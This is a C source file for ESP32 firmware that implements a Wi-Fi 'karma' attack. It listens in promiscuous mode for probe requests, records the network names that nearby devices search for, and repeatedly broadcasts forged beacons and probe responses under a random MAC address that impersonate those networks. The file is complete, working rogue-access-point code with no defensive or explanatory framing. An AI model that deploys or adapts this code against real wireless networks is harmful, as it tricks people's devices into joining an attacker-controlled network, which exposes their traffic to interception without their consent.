#include <string.h>
#include <stdint.h>
#include "karma.h"
#include "wifi_mgr.h"
#include "pcap.h"
#include "esp_wifi.h"
#include "esp_random.h"
#include "app_log.h"

static const char *TAG = "karma";
static volatile bool s_run = false;
static TaskHandle_t s_task = NULL;
static SemaphoreHandle_t s_lock;
static char s_ssids[20][33];
static uint8_t s_ssid_seen[20];
static size_t s_ssid_count = 0;
static uint32_t s_sent = 0;
static uint32_t s_probes = 0;

static void ensure_lock(void){ if(!s_lock) s_lock = xSemaphoreCreateMutex(); }

static void add_ssid(const char *ssid)
{
    if (!ssid || !ssid[0]) return;
    ensure_lock();
    xSemaphoreTake(s_lock, portMAX_DELAY);
    for (size_t i=0;i<s_ssid_count;i++) {
        if (strncmp(s_ssids[i], ssid, 32)==0) { s_ssid_seen[i]++; xSemaphoreGive(s_lock); return; }
    }
    if (s_ssid_count < 20) {
        strncpy(s_ssids[s_ssid_count], ssid, 32);
        s_ssids[s_ssid_count][32] = 0;
        s_ssid_seen[s_ssid_count] = 1;
        s_ssid_count++;
        app_log("karma: probe for SSID '%s'", ssid);
    }
    xSemaphoreGive(s_lock);
}

static inline uint16_t u16(const uint8_t *p){ return p[0] | ((uint16_t)p[1]<<8); }

static void karma_rx(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_run) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;
    uint16_t fc = u16(p);
    uint8_t ftype = (fc >> 2) & 0x3;
    uint8_t stype = (fc >> 4) & 0xf;
    /* probe request: mgmt subtype 4 */
    if (ftype != 0 || stype != 4) return;
    s_probes++;
    /* parse tagged params starting at 24 */
    int pos = 24;
    while (pos + 2 <= (int)len) {
        uint8_t id = p[pos];
        uint8_t elen = p[pos+1];
        if (pos + 2 + elen > (int)len) break;
        if (id == 0 && elen > 0 && elen <= 32) {
            char ssid[33];
            memcpy(ssid, p + pos + 2, elen);
            ssid[elen] = 0;
            /* ignore wildcard/broadcast */
            bool allzero = true;
            for (int i=0;i<elen;i++) if (ssid[i] != 0) { allzero = false; break; }
            if (!allzero) add_ssid(ssid);
            return;
        }
        pos += 2 + elen;
    }
}

static void random_mac(uint8_t mac[6]) { esp_fill_random(mac, 6); mac[0] = (mac[0] | 0x02) & 0xfe; }

static void build_beacon(uint8_t *f, size_t *len, const char *ssid, uint8_t ch, const uint8_t mac[6])
{
    memset(f, 0, 160);
    f[0]=0x80; f[1]=0x00;
    memset(f+4, 0xff, 6);
    memcpy(f+10, mac, 6);
    memcpy(f+16, mac, 6);
    f[32]=0x64; f[33]=0x00;
    f[34]=0x01; f[35]=0x04; /* capability: ESS */
    uint8_t *pp = f+36;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *pp++=0; *pp++=ssid_len; memcpy(pp, ssid, ssid_len); pp+=ssid_len;
    uint8_t rates[] = {0x82,0x84,0x8b,0x96,0x0c,0x18,0x30,0x48};
    *pp++=1; *pp++=sizeof(rates); memcpy(pp,rates,sizeof(rates)); pp+=sizeof(rates);
    *pp++=3; *pp++=1; *pp++=ch;
    *len = pp - f;
}

static void build_probe_resp(uint8_t *f, size_t *len, const char *ssid, uint8_t ch, const uint8_t mac[6], const uint8_t dst[6])
{
    memset(f, 0, 160);
    f[0]=0x50; f[1]=0x00; /* probe response */
    memcpy(f+4, dst, 6);
    memcpy(f+10, mac, 6);
    memcpy(f+16, mac, 6);
    f[32]=0x64; f[33]=0x00;
    f[34]=0x01; f[35]=0x04;
    uint8_t *pp = f+36;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *pp++=0; *pp++=ssid_len; memcpy(pp, ssid, ssid_len); pp+=ssid_len;
    uint8_t rates[] = {0x82,0x84,0x8b,0x96,0x0c,0x18,0x30,0x48};
    *pp++=1; *pp++=sizeof(rates); memcpy(pp,rates,sizeof(rates)); pp+=sizeof(rates);
    *pp++=3; *pp++=1; *pp++=ch;
    *len = pp - f;
}

static void karma_task(void *arg)
{
    int duration_sec = (int)(intptr_t)arg;
    TickType_t start = xTaskGetTickCount();
    uint8_t mac[6]; random_mac(mac);
    const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    while (s_run) {
        if (duration_sec > 0 && (xTaskGetTickCount() - start) > pdMS_TO_TICKS(duration_sec*1000)) break;
        /* snapshot ssids */
        char local[20][33]; size_t n=0;
        ensure_lock();
        xSemaphoreTake(s_lock, portMAX_DELAY);
        n = s_ssid_count; if (n>20) n=20;
        for (size_t i=0;i<n;i++) memcpy(local[i], s_ssids[i], 33);
        xSemaphoreGive(s_lock);

        if (n == 0) {
            /* send a generic probe response/beacon bait? no, just wait */
            vTaskDelay(pdMS_TO_TICKS(200));
            continue;
        }
        for (size_t i=0;i<n && s_run;i++) {
            uint8_t frame[160]; size_t flen=0;
            build_beacon(frame, &flen, local[i], app_state_get()->channel, mac);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
            s_sent++;
            /* also a probe response to broadcast to increase visibility */
            build_probe_resp(frame, &flen, local[i], app_state_get()->channel, mac, bcast);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
            s_sent++;
            vTaskDelay(pdMS_TO_TICKS(30));
        }
        vTaskDelay(pdMS_TO_TICKS(150));
    }
    s_run = false;
    wifi_mgr_stop_promisc();
    app_state_get()->active = false;
    if (app_state_get()->mode == MODE_ACTIVE) app_state_get()->mode = MODE_IDLE;
    app_log("karma: stopped probes_seen=%u frames_sent=%u ssids=%u", (unsigned)s_probes, (unsigned)s_sent, (unsigned)s_ssid_count);
    s_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t karma_start(uint8_t channel, int duration_sec)
{
    if (s_run) return ESP_ERR_INVALID_STATE;
    app_state_t *st = app_state_get();
    if (st->sniffing || st->capturing) return ESP_ERR_INVALID_STATE;
    ensure_lock();
    xSemaphoreTake(s_lock, portMAX_DELAY);
    s_ssid_count = 0;
    memset(s_ssids, 0, sizeof(s_ssids));
    memset(s_ssid_seen, 0, sizeof(s_ssid_seen));
    xSemaphoreGive(s_lock);
    s_sent = 0; s_probes = 0;
    if (channel < 1 || channel > 14) channel = 1;
    wifi_mgr_set_channel(channel);
    s_run = true;
    esp_err_t err = wifi_mgr_start_promisc(karma_rx);
    if (err != ESP_OK) { s_run = false; return err; }
    st->active = true;
    st->mode = MODE_ACTIVE;
    if (xTaskCreate(karma_task, "karma", 4096, (void*)(intptr_t)duration_sec, 5, &s_task) != pdPASS) {
        s_run = false; wifi_mgr_stop_promisc(); st->active=false; st->mode=MODE_IDLE; return ESP_ERR_NO_MEM;
    }
    app_log("karma: started ch=%u dur=%ds (listening for probes, responding with beacons)", channel, duration_sec);
    return ESP_OK;
}

esp_err_t karma_stop(void)
{
    s_run = false;
    return ESP_OK;
}

size_t karma_get_ssids(char out[][33], size_t max)
{
    ensure_lock();
    xSemaphoreTake(s_lock, portMAX_DELAY);
    size_t n = s_ssid_count < max ? s_ssid_count : max;
    for (size_t i=0;i<n;i++) { strncpy(out[i], s_ssids[i], 32); out[i][32]=0; }
    xSemaphoreGive(s_lock);
    return n;
}

uint32_t karma_sent(void) { return s_sent; }
